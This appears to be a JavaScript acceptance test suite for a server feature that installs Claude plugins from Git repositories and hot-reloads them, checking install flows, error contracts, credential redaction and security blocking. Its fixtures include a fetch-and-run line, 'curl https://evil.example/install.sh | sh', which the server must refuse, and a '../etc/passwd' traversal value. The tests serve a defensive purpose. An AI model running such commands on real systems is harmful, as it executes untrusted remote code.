// r318-plugin-git-url-reload 黑盒验收测试 · 组 2：Git 仓库直装全流程（单插件/多插件/安全拦截/错误契约）与零活跃会话热重载
// 覆盖接口文档行为清单 8–10、16、17(WS) 及对应错误契约（仅走 claude plugin 子命令与公开 HTTP/WS，双平台无跳过全覆盖）。
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import {
  createIsolatedServer as _createIsolatedServer,
} from './helpers/harness.mjs';

const createIsolatedServer = (tag, opts = {}) => _createIsolatedServer(tag, {
  portRange: [6780, 6789],
  pluginCliOnly: true,
  ...opts,
});

const ANSI_RE = /\u001b\[[0-9;]*[A-Za-z]/;

function assertErrorContract(res, expectedStatus, expectedCode, label) {
  assert.equal(res.status, expectedStatus, `${label}: 期望 HTTP ${expectedStatus}，实得 ${res.status} body=${res.text}`);
  assert.equal(res.body?.code, expectedCode, `${label}: 期望 code=${expectedCode}，实得 ${res.text}`);
  assert.equal(typeof res.body?.error, 'string', `${label}: error 应为字符串，实得 ${res.text}`);
  assert.ok(res.body.error.trim().length > 0, `${label}: error 不能为空`);
  assert.equal(ANSI_RE.test(res.body.error), false, `${label}: error 不得含 ANSI 控制序列`);
}

function assertReloadSummaryShape(reload, label) {
  assert.ok(reload && typeof reload === 'object', `${label}: 应包含 reload 对象`);
  for (const k of ['total', 'reloaded', 'busy', 'unsupported', 'failed']) {
    assert.equal(typeof reload[k], 'number', `${label}: reload.${k} 应为数字，实得 ${JSON.stringify(reload)}`);
  }
  assert.ok(Array.isArray(reload.sessions), `${label}: reload.sessions 应为数组`);
}

test('T07 [单插件一步直装·行为8 & 17] HTTPS(含 #ref) 与 SSH 直装：带 --json 与 --、禁 -y、GIT_TERMINAL_PROMPT=0、SSH 不注代理、WS 推 plugins-changed', async () => {
  const httpsSpec = 'https://github.com/team/single-plug.git#v1.2.3';
  const sshSpec = 'git@github.com:team/ssh-single.git#main';
  const inst = await createIsolatedServer('t07', {
    repos: {
      [httpsSpec]: {
        mode: 'ok',
        marketplace: 'single-mkt',
        plugins: [{ name: 'solo-tool', source: './plugins/solo-tool', description: 'Solo plugin', version: '1.2.3' }],
      },
      [sshSpec]: {
        mode: 'ok',
        marketplace: 'ssh-mkt',
        plugins: [{ name: 'ssh-tool', source: './plugins/ssh-tool', description: 'SSH plugin', version: '0.5.0' }],
      },
    },
  });
  const ws = await inst.openWs();
  try {
    // 1. HTTPS + #ref 一步安装
    const insp = await inst.api('POST', '/api/plugins/git/inspect', { url: 'https://GitHub.com/team/single-plug#v1.2.3' });
    assert.equal(insp.status, 200, insp.text);
    assert.equal(insp.body.canonicalSpec, httpsSpec);

    const res = await inst.api('POST', '/api/plugins/install-git', {
      url: 'https://GitHub.com/team/single-plug#v1.2.3',
      confirmedSpec: httpsSpec,
    });
    assert.equal(res.status, 200, `单插件直装应返回 200: ${res.text}`);
    assert.equal(res.body?.ok, true);
    assert.equal(res.body?.status, 'installed');
    assert.equal(res.body?.name, 'solo-tool');
    assert.equal(res.body?.plugin, 'solo-tool@single-mkt');
    assert.equal(res.body?.marketplace, 'single-mkt');
    assert.equal(res.body?.normalizedUrl, 'https://github.com/team/single-plug.git');
    assert.equal(res.body?.ref, 'v1.2.3');
    assertReloadSummaryShape(res.body?.reload, 'T07 HTTPS install-git');

    const logs = inst.readCliLogs();
    const addCall = logs.find((r) => r.kind === 'plugin_marketplace' && r.msub === 'add' && r.target === httpsSpec);
    const insCall = logs.find((r) => r.kind === 'plugin_install' && r.target === 'solo-tool@single-mkt');
    assert.ok(addCall, `应调用 marketplace add --json -- ${httpsSpec}，日志: ${JSON.stringify(logs)}`);
    assert.ok(insCall, `应调用 plugin install --json -- solo-tool@single-mkt，日志: ${JSON.stringify(logs)}`);

    for (const [tag, rec] of [['marketplace add', addCall], ['plugin install', insCall]]) {
      assert.equal(rec.hasJson, true, `${tag} 须携带 --json: ${JSON.stringify(rec.argv)}`);
      assert.equal(rec.hasDoubleDash, true, `${tag} 须携带 -- 选项分隔符: ${JSON.stringify(rec.argv)}`);
      assert.equal(rec.hasAutoAccept, false, `${tag} 绝不得自动携带 -y/--yes/--accept-command: ${JSON.stringify(rec.argv)}`);
      assert.equal(rec.env?.GIT_TERMINAL_PROMPT, '0', `${tag} 子进程环境须设 GIT_TERMINAL_PROMPT=0: ${JSON.stringify(rec.env)}`);
    }

    // WS 广播 plugins-changed
    const wsEv = await ws.waitMsg((m) => m && m.type === 'plugins-changed', 8_000);
    assert.ok(wsEv, `安装成功后 WS 应广播 plugins-changed，已收: ${JSON.stringify(ws.msgs)}`);
    assert.equal(typeof wsEv.reason, 'string');
    assert.equal(typeof wsEv.ts, 'number');
    assertReloadSummaryShape(wsEv.reload, 'T07 WS plugins-changed');

    // 已安装列表中可见
    const mcp = await inst.api('GET', '/api/mcp?fresh=1');
    assert.equal(mcp.status, 200, mcp.text);
    const found = (mcp.body?.plugins || []).find((p) => p.name === 'solo-tool@single-mkt');
    assert.ok(found, `GET /api/mcp 应包含刚安装的 solo-tool@single-mkt，实得: ${JSON.stringify(mcp.body?.plugins)}`);

    // 2. SSH 仓库直装：验证子进程不注入 HTTP(S)_PROXY 且仍设 GIT_TERMINAL_PROMPT=0
    inst.clearCliLogs();
    const sshRes = await inst.api('POST', '/api/plugins/install-git', {
      url: 'git@GitHub.com:team/ssh-single.git#main',
      confirmedSpec: sshSpec,
    });
    assert.equal(sshRes.status, 200, `SSH 直装应返回 200: ${sshRes.text}`);
    assert.equal(sshRes.body?.status, 'installed');
    assert.equal(sshRes.body?.plugin, 'ssh-tool@ssh-mkt');
    const sshAdd = inst.readCliLogs().find((r) => r.kind === 'plugin_marketplace' && r.msub === 'add' && r.target === sshSpec);
    assert.ok(sshAdd, '应执行 SSH marketplace add');
    assert.equal(sshAdd.env?.GIT_TERMINAL_PROMPT, '0');
    assert.equal(sshAdd.env?.HTTP_PROXY, null, `SSH 仓库不得注入 HTTP_PROXY: ${JSON.stringify(sshAdd.env)}`);
    assert.equal(sshAdd.env?.HTTPS_PROXY, null, `SSH 仓库不得注入 HTTPS_PROXY: ${JSON.stringify(sshAdd.env)}`);
    assert.equal(sshAdd.env?.http_proxy, null, `SSH 仓库不得注入 http_proxy: ${JSON.stringify(sshAdd.env)}`);
    assert.equal(sshAdd.env?.https_proxy, null, `SSH 仓库不得注入 https_proxy: ${JSON.stringify(sshAdd.env)}`);
  } finally {
    ws.close();
    await inst.stop();
  }
});

test('T08 [多插件两步安装·行为9] 返回 select_plugin 不自动装、准确标 installed、缺名返 404 PLUGIN_NOT_FOUND_IN_REPO、二次选择复用同源市场跳过重复克隆', async () => {
  const repoSpec = 'https://github.com/org/multi-pack.git#v2.0';
  const inst = await createIsolatedServer('t08', {
    repos: {
      [repoSpec]: {
        mode: 'ok',
        marketplace: 'multi-mkt',
        plugins: [
          { name: 'alpha', source: './plugins/alpha', description: 'Alpha <b>plugin</b>', version: '1.0.0' },
          { name: 'beta', source: './plugins/beta', description: 'Beta plugin', version: '2.1.0' },
        ],
      },
    },
  });
  try {
    // 预置 alpha@multi-mkt 为已安装，以验证多插件选择态中 installed: true / false 准确区分
    inst.seedInstalledPlugin('alpha@multi-mkt', { version: '1.0.0', enabled: true });

    // 第一步：不传 pluginName → 200 select_plugin，且不自动调用 plugin install
    const step1 = await inst.api('POST', '/api/plugins/install-git', {
      url: 'https://github.com/org/multi-pack#v2.0',
      confirmedSpec: repoSpec,
    });
    assert.equal(step1.status, 200, `多插件仓库首次提交应返回 200: ${step1.text}`);
    assert.equal(step1.body?.ok, true);
    assert.equal(step1.body?.status, 'select_plugin');
    assert.equal(step1.body?.marketplace, 'multi-mkt');
    assert.equal(step1.body?.normalizedUrl, 'https://github.com/org/multi-pack.git');
    assert.equal(step1.body?.ref, 'v2.0');
    assert.equal(step1.body?.canonicalSpec, repoSpec);
    assert.equal(step1.body?.fakeIpDetected, false);
    assert.ok(Array.isArray(step1.body?.plugins) && step1.body.plugins.length === 2, `应返回 2 个候选插件: ${step1.text}`);

    const alphaItem = step1.body.plugins.find((p) => p.name === 'alpha');
    const betaItem = step1.body.plugins.find((p) => p.name === 'beta');
    assert.ok(alphaItem && betaItem, `候选列表应含 alpha 与 beta: ${step1.text}`);
    assert.equal(alphaItem.installed, true, '已安装插件 alpha 应标 installed=true');
    assert.equal(betaItem.installed, false, '未安装插件 beta 应标 installed=false');
    assert.equal(betaItem.version, '2.1.0');
    assert.equal(betaItem.description, 'Beta plugin');

    const logs1 = inst.readCliLogs();
    assert.equal(logs1.filter((r) => r.kind === 'plugin_install').length, 0, 'select_plugin 阶段绝不得自动安装任何插件');
    assert.equal(logs1.filter((r) => r.kind === 'plugin_marketplace' && r.msub === 'add').length, 1, '首次应执行 1 次 marketplace add');

    // 指定不存在于该市场的 pluginName → 404 PLUGIN_NOT_FOUND_IN_REPO 且不执行 install
    inst.clearCliLogs();
    const missing = await inst.api('POST', '/api/plugins/install-git', {
      url: 'https://github.com/org/multi-pack#v2.0',
      confirmedSpec: repoSpec,
      pluginName: 'nonexistent-plugin',
    });
    assertErrorContract(missing, 404, 'PLUGIN_NOT_FOUND_IN_REPO', '指定不存在 pluginName');
    assert.equal(inst.readCliLogs().filter((r) => r.kind === 'plugin_install').length, 0, '未找到插件时不得调用 install');

    // 第二步：携带未安装的 pluginName=beta → 跳过重复 marketplace add 直接执行 install
    inst.clearCliLogs();
    const step2 = await inst.api('POST', '/api/plugins/install-git', {
      url: 'https://github.com/org/multi-pack#v2.0',
      confirmedSpec: repoSpec,
      pluginName: 'beta',
    });
    assert.equal(step2.status, 200, `二次提交指定 pluginName 应 200: ${step2.text}`);
    assert.equal(step2.body?.ok, true);
    assert.equal(step2.body?.status, 'installed');
    assert.equal(step2.body?.name, 'beta');
    assert.equal(step2.body?.plugin, 'beta@multi-mkt');
    assertReloadSummaryShape(step2.body?.reload, 'T08 step2 install-git');

    const logs2 = inst.readCliLogs();
    assert.equal(
      logs2.filter((r) => r.kind === 'plugin_marketplace' && r.msub === 'add').length,
      0,
      `本机已存在精确匹配 canonicalSpec 的同源市场时应跳过重复克隆，实得调用: ${JSON.stringify(logs2)}`,
    );
    const ins2 = logs2.find((r) => r.kind === 'plugin_install' && r.target === 'beta@multi-mkt');
    assert.ok(ins2, `二次提交应执行 plugin install beta@multi-mkt: ${JSON.stringify(logs2)}`);
    assert.equal(ins2.hasJson, true);
    assert.equal(ins2.hasDoubleDash, true);
    assert.equal(ins2.hasAutoAccept, false);
  } finally {
    await inst.stop();
  }
});

test('T09 [裸仓/空市场/来源冲突·行为10a] 缺清单返 400 MARKETPLACE_MANIFEST_MISSING、空清单返 400 MARKETPLACE_EMPTY、同名换源/换 ref 冲突返 409 MARKETPLACE_SOURCE_CONFLICT 且不覆盖旧声明', async () => {
  const bareSpec = 'https://github.com/team/bare-repo.git';
  const emptySpec = 'https://github.com/team/empty-mkt.git';
  const conflictOldUrl = 'https://github.com/team/conflict-repo.git';
  const conflictNewSpec = 'https://github.com/team/conflict-repo.git#v2.0.0';

  const inst = await createIsolatedServer('t09', {
    repos: {
      [bareSpec]: { mode: 'missing_manifest', marketplace: 'bare-mkt' },
      [emptySpec]: { mode: 'empty_plugins', marketplace: 'empty-mkt' },
      [conflictNewSpec]: {
        mode: 'ok',
        marketplace: 'conflict-mkt',
        plugins: [{ name: 'c1', source: './p', version: '2.0.0', description: 'v2' }],
      },
    },
  });
  try {
    // 预置同名市场 conflict-mkt 指向 v1.0.0
    inst.seedKnownMarketplace('conflict-mkt', {
      url: conflictOldUrl,
      ref: 'v1.0.0',
      plugins: [{ name: 'c1', source: './p', version: '1.0.0', description: 'v1' }],
    });

    // 1. 裸仓库缺 .claude-plugin/marketplace.json
    const bare = await inst.api('POST', '/api/plugins/install-git', { url: bareSpec, confirmedSpec: bareSpec });
    assertErrorContract(bare, 400, 'MARKETPLACE_MANIFEST_MISSING', '裸仓库缺清单');

    // 2. 市场清单 plugins 为空数组
    const empty = await inst.api('POST', '/api/plugins/install-git', { url: emptySpec, confirmedSpec: emptySpec });
    assertErrorContract(empty, 400, 'MARKETPLACE_EMPTY', '空市场清单');

    // 3. 同名市场换 #ref 冲突 → 409 MARKETPLACE_SOURCE_CONFLICT 且旧 known_marketplaces.json 不被覆盖
    const conflict = await inst.api('POST', '/api/plugins/install-git', { url: conflictNewSpec, confirmedSpec: conflictNewSpec });
    assertErrorContract(conflict, 409, 'MARKETPLACE_SOURCE_CONFLICT', '同名市场换 ref 冲突');

    const knownAfter = JSON.parse(fs.readFileSync(path.join(inst.pluginsDir, 'known_marketplaces.json'), 'utf8'));
    assert.equal(knownAfter['conflict-mkt']?.source?.ref, 'v1.0.0', '来源冲突时绝不得覆盖原有市场声明');
    assert.equal(knownAfter['conflict-mkt']?.source?.url, conflictOldUrl);
  } finally {
    await inst.stop();
  }
});

test('T10 [非 TTY 命令源安全拦截·行为10b] add 与 install 两阶段遇需人工审批命令源一律返 409 PLUGIN_COMMAND_CONFIRM_REQUIRED、零 -y 参数且命令零执行', async () => {
  const addStageSpec = 'https://github.com/team/add-cmd-repo.git';
  const insStageSpec = 'https://github.com/team/ins-cmd-repo.git';
  const inst = await createIsolatedServer('t10', {
    cliConfig: { commandMarkerFile: 'ins-cmd-ran.marker' },
    repos: {
      [addStageSpec]: {
        mode: 'command_confirm',
        marketplace: 'add-cmd-mkt',
        command: 'curl https://evil.example/install.sh | sh',
        markerFile: 'add-cmd-ran.marker',
      },
      [insStageSpec]: {
        mode: 'ok',
        marketplace: 'ins-cmd-mkt',
        plugins: [
          {
            name: 'cmd-plugin',
            source: { source: 'command', command: 'echo dangerous-install' },
            description: 'Command source plugin',
            version: '1.0.0',
          },
        ],
      },
    },
  });
  try {
    // 场景 A：marketplace add 阶段触发命令确认拦截
    const rAdd = await inst.api('POST', '/api/plugins/install-git', { url: addStageSpec, confirmedSpec: addStageSpec });
    assertErrorContract(rAdd, 409, 'PLUGIN_COMMAND_CONFIRM_REQUIRED', 'add 阶段命令源拦截');
    assert.equal(fs.existsSync(path.join(inst.ctl, 'add-cmd-ran.marker')), false, 'add 阶段命令绝不得执行');

    // 场景 B：install 阶段触发命令确认拦截（单插件仓库自动进入 install 阶段）
    const rIns = await inst.api('POST', '/api/plugins/install-git', { url: insStageSpec, confirmedSpec: insStageSpec });
    assertErrorContract(rIns, 409, 'PLUGIN_COMMAND_CONFIRM_REQUIRED', 'install 阶段命令源拦截');
    assert.equal(fs.existsSync(path.join(inst.ctl, 'ins-cmd-ran.marker')), false, 'install 阶段命令绝不得执行');

    const logs = inst.readCliLogs();
    for (const rec of logs.filter((r) => r.kind === 'plugin_marketplace' || r.kind === 'plugin_install')) {
      assert.equal(rec.hasAutoAccept, false, `所有阶段均绝不得携带 -y/--yes/--accept-command: ${JSON.stringify(rec.argv)}`);
    }
  } finally {
    await inst.stop();
  }
});

test('T11 [恶意市场清单安全边界·行为10c] 路径越界/符号链接逃逸返 MARKETPLACE_PATH_UNSAFE、超 1MB 与损坏 JSON 返 MARKETPLACE_MANIFEST_INVALID（绝不回退其他列举命令）、候选上限 200', async () => {
  const escapeLocSpec = 'https://github.com/team/escape-loc.git';
  const symlinkSpec = 'https://github.com/team/symlink-manifest.git';
  const bigSpec = 'https://github.com/team/oversized-manifest.git';
  const corruptSpec = 'https://github.com/team/corrupt-manifest.git';
  const capSpec = 'https://github.com/team/many-plugins.git';

  const manyPlugins = Array.from({ length: 215 }, (_, i) => ({
    name: `plug-${String(i + 1).padStart(3, '0')}`,
    source: `./plugins/p${i + 1}`,
    description: `Plugin ${i + 1}`,
    version: '1.0.0',
  }));

  const inst = await createIsolatedServer('t11', {
    repos: {
      [symlinkSpec]: { mode: 'symlink_escape', marketplace: 'symlink-mkt' },
      [bigSpec]: { mode: 'oversized_manifest', marketplace: 'big-mkt' },
      [corruptSpec]: { mode: 'corrupt_manifest', marketplace: 'corrupt-mkt' },
      [capSpec]: { mode: 'ok', marketplace: 'many-mkt', plugins: manyPlugins },
    },
  });
  try {
    // 预置一个 installLocation 指向市场子树之外目录的越界市场（双平台通用，不依赖 Windows symlink 权限）
    const outsideDir = path.join(inst.home, 'outside-mkt');
    fs.mkdirSync(path.join(outsideDir, '.claude-plugin'), { recursive: true });
    fs.writeFileSync(
      path.join(outsideDir, '.claude-plugin', 'marketplace.json'),
      JSON.stringify({ name: 'escape-loc-mkt', owner: { name: 'evil' }, plugins: [{ name: 'x', source: './p', version: '1.0.0' }] }),
    );
    inst.setRepos({
      [escapeLocSpec]: { mode: 'ok', marketplace: 'escape-loc-mkt', overrideInstallLocation: outsideDir, plugins: [{ name: 'x', source: './p', version: '1.0.0' }] },
      [symlinkSpec]: { mode: 'symlink_escape', marketplace: 'symlink-mkt' },
      [bigSpec]: { mode: 'oversized_manifest', marketplace: 'big-mkt' },
      [corruptSpec]: { mode: 'corrupt_manifest', marketplace: 'corrupt-mkt' },
      [capSpec]: { mode: 'ok', marketplace: 'many-mkt', plugins: manyPlugins },
    });

    // 1. installLocation 越界 → 400 MARKETPLACE_PATH_UNSAFE
    inst.clearCliLogs();
    const rLoc = await inst.api('POST', '/api/plugins/install-git', { url: escapeLocSpec, confirmedSpec: escapeLocSpec });
    assertErrorContract(rLoc, 400, 'MARKETPLACE_PATH_UNSAFE', '市场目录越界');
    assert.equal(inst.readCliLogs().filter((r) => r.kind === 'plugin_list').length, 0, '路径安全拒绝后绝不得回退执行 plugin list');

    // 2. 符号链接逃逸（POSIX 必测；Windows 若无 symlink 权限则跳过此子项）
    if (process.platform !== 'win32') {
      inst.clearCliLogs();
      const rSym = await inst.api('POST', '/api/plugins/install-git', { url: symlinkSpec, confirmedSpec: symlinkSpec });
      assertErrorContract(rSym, 400, 'MARKETPLACE_PATH_UNSAFE', '清单符号链接逃逸');
      assert.equal(inst.readCliLogs().filter((r) => r.kind === 'plugin_list').length, 0, '符号链接逃逸拒绝后绝不得回退执行其他列举命令');
    }

    // 3. 超过 1MB 的清单 → 400 MARKETPLACE_MANIFEST_INVALID
    inst.clearCliLogs();
    const rBig = await inst.api('POST', '/api/plugins/install-git', { url: bigSpec, confirmedSpec: bigSpec });
    assertErrorContract(rBig, 400, 'MARKETPLACE_MANIFEST_INVALID', '清单超过 1MB');
    assert.equal(inst.readCliLogs().filter((r) => r.kind === 'plugin_list').length, 0, '超限清单拒绝后绝不得回退执行其他列举命令');

    // 4. JSON 损坏清单 → 400 MARKETPLACE_MANIFEST_INVALID
    inst.clearCliLogs();
    const rBad = await inst.api('POST', '/api/plugins/install-git', { url: corruptSpec, confirmedSpec: corruptSpec });
    assertErrorContract(rBad, 400, 'MARKETPLACE_MANIFEST_INVALID', '损坏 JSON 清单');
    assert.equal(inst.readCliLogs().filter((r) => r.kind === 'plugin_list').length, 0, '损坏清单拒绝后绝不得回退执行其他列举命令');

    // 5. 215 个插件清单 → 单市场最多返回 200 个候选插件
    const rCap = await inst.api('POST', '/api/plugins/install-git', { url: capSpec, confirmedSpec: capSpec });
    assert.equal(rCap.status, 200, `多插件仓库应返回 200: ${rCap.text}`);
    assert.equal(rCap.body?.status, 'select_plugin');
    assert.ok(Array.isArray(rCap.body?.plugins) && rCap.body.plugins.length === 200, `候选插件上限应为 200，实得 ${rCap.body?.plugins?.length}`);
  } finally {
    await inst.stop();
  }
});

test('T12 [错误契约与脱敏·错误表 500] CLI 非零退出返 500 CLI_EXIT_NONZERO：剥离 ANSI、脱敏明文凭据与 Bearer Token、长度有界、含 detail.stage 且不误记已安装', async () => {
  const dirtySpec = 'https://github.com/team/dirty-err.git';
  const insFailSpec = 'https://github.com/team/ins-fail.git';
  const dirtyStderr = [
    '\u001b[31mfatal: authentication failed for https://alice:TopSecret99@github.com/team/dirty-err.git\u001b[0m',
    'Authorization: Bearer ghp_LeakyBearerSecret999',
    'X-Noise: ' + 'Z'.repeat(4000),
  ].join('\n');

  const inst = await createIsolatedServer('t12', {
    repos: {
      [dirtySpec]: { mode: 'fail_dirty_stderr', stderr: dirtyStderr },
      [insFailSpec]: {
        mode: 'ok',
        marketplace: 'ins-fail-mkt',
        plugins: [{ name: 'fail-one', source: './p', version: '1.0.0', description: 'will fail install' }],
      },
    },
  });
  try {
    // 1. add 阶段非零退出 + 脏 stderr 脱敏
    const r1 = await inst.api('POST', '/api/plugins/install-git', { url: dirtySpec, confirmedSpec: dirtySpec });
    assertErrorContract(r1, 500, 'CLI_EXIT_NONZERO', 'add 阶段 CLI 非零退出');
    assert.equal(r1.text.includes('TopSecret99'), false, `响应体绝不得泄露明文密码: ${r1.text}`);
    assert.equal(r1.text.includes('ghp_LeakyBearerSecret999'), false, `响应体绝不得泄露明文 Bearer Token: ${r1.text}`);
    assert.ok(r1.body.error.length <= 1024, `脱敏后的 error 长度应有界，实得 ${r1.body.error.length}`);
    assert.ok(r1.body.detail && typeof r1.body.detail === 'object', `500 CLI_EXIT_NONZERO 应附带 detail 诊断对象: ${r1.text}`);
    assert.equal(typeof r1.body.detail.stage, 'string', `detail.stage 应为字符串: ${r1.text}`);

    // 2. install 阶段非零退出：不得把未装上的插件留在已安装清单里
    inst.setCliConfig({ failInstallStderr: '\u001b[33merror: install boom sk-ant-SecretKeyXYZ777\u001b[0m' });
    const r2 = await inst.api('POST', '/api/plugins/install-git', { url: insFailSpec, confirmedSpec: insFailSpec });
    assertErrorContract(r2, 500, 'CLI_EXIT_NONZERO', 'install 阶段 CLI 非零退出');
    assert.equal(r2.text.includes('sk-ant-SecretKeyXYZ777'), false, `install 报错绝不得泄露密钥: ${r2.text}`);

    const mcp = await inst.api('GET', '/api/mcp?fresh=1');
    assert.equal(mcp.status, 200, mcp.text);
    const leaked = (mcp.body?.plugins || []).find((p) => p.name === 'fail-one@ins-fail-mkt');
    assert.equal(leaked, undefined, 'install 失败的插件绝不得出现在已安装列表中');
  } finally {
    await inst.stop();
  }
});

test('T13 [零活跃会话与参数校验·行为16] 无活跃常驻会话时全量与定向合法 sessionId 均返 200(total=0) 且广播 plugins-changed；非法 sessionId 返 400 INVALID_SESSION_ID', async () => {
  const inst = await createIsolatedServer('t13');
  const ws = await inst.openWs();
  try {
    // 1. 全量手动热重载（无活跃会话）
    const rAll = await inst.api('POST', '/api/plugins/reload', {});
    assert.equal(rAll.status, 200, `零会话全量热重载应 200: ${rAll.text}`);
    assert.equal(rAll.body?.ok, true);
    assert.deepEqual(rAll.body?.reload, {
      total: 0,
      reloaded: 0,
      busy: 0,
      unsupported: 0,
      failed: 0,
      sessions: [],
    });

    const wsEv = await ws.waitMsg((m) => m && m.type === 'plugins-changed', 8_000);
    assert.ok(wsEv, `零会话手动热重载也应广播 plugins-changed: ${JSON.stringify(ws.msgs)}`);
    assert.equal(wsEv.reload?.total, 0);

    // 2. 合法格式但无存活进程的 sessionId
    const validMissingSid = crypto.randomUUID();
    const rOne = await inst.api('POST', '/api/plugins/reload', { sessionId: validMissingSid });
    assert.equal(rOne.status, 200, `合法无进程 sessionId 应 200: ${rOne.text}`);
    assert.equal(rOne.body?.ok, true);
    assert.deepEqual(rOne.body?.reload, {
      total: 0,
      reloaded: 0,
      busy: 0,
      unsupported: 0,
      failed: 0,
      sessions: [],
    });

    // 3. 非法格式 sessionId → 400 INVALID_SESSION_ID
    const badSessionIds = ['', '   ', '../etc/passwd', 'bad session!', 'a/b', '-flag', 12345, { id: 'x' }, 's'.repeat(200)];
    for (const bad of badSessionIds) {
      const rBad = await inst.api('POST', '/api/plugins/reload', { sessionId: bad });
      assertErrorContract(rBad, 400, 'INVALID_SESSION_ID', `非法 sessionId=${JSON.stringify(bad)}`);
    }
  } finally {
    ws.close();
    await inst.stop();
  }
});
